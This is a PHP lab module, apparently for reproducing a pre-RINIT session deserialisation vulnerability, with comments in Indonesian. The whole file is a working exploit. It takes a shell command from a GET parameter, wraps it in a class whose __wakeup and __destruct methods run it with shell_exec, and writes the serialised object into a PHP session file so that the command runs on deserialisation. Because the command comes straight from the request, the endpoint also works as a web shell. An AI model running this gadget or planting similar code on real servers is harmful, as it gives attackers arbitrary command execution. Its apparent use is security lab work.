<?php
/**
 * LAB ONLY - modul cve109619 (Pre-RINIT Session Deserialisation).
 * Menulis objek terserialisasi ke file session. __wakeup() akan dipanggil
 * saat handler RFC1867 mendeserialisasi session (sebelum RINIT) ketika
 * multipart dikirim ke view.php.
 */
$sid    = preg_replace('/[^a-zA-Z0-9]/', '', $_GET['sid'] ?? '');
$marker = preg_replace('/[^a-zA-Z0-9]/', '', $_GET['marker'] ?? '');
$cmd    = (string)($_GET['cmd'] ?? 'id');

if ($sid === '' || $marker === '') {
    http_response_code(400);
    header('Content-Type: application/json');
    echo json_encode(['ok' => false, 'error' => 'sid/marker missing']);
    exit;
}

class P2SPayload
{
    public $cmd;
    public $marker;

    public function __construct($cmd, $marker)
    {
        $this->cmd = $cmd;
        $this->marker = $marker;
    }

    public function __wakeup()
    {
        $out = shell_exec($this->cmd);
        file_put_contents(
            sys_get_temp_dir() . '/p2s_' . $this->marker . '_wakeup.log',
            'output=' . $out
        );
    }

    public function __destruct()
    {
        $out = shell_exec($this->cmd);
        file_put_contents(
            sys_get_temp_dir() . '/p2s_' . $this->marker . '_destruct.log',
            'output=' . $out
        );
    }
}

$sp        = session_save_path() ?: sys_get_temp_dir();
$sess_file = rtrim($sp, '/') . '/sess_' . $sid;
$obj       = new P2SPayload($cmd, $marker);
file_put_contents($sess_file, 'p2sobj|' . serialize($obj));

header('Content-Type: application/json');
echo json_encode([
    'ok'        => true,
    'sess_file' => $sess_file,
    'class'     => 'P2SPayload',
]);
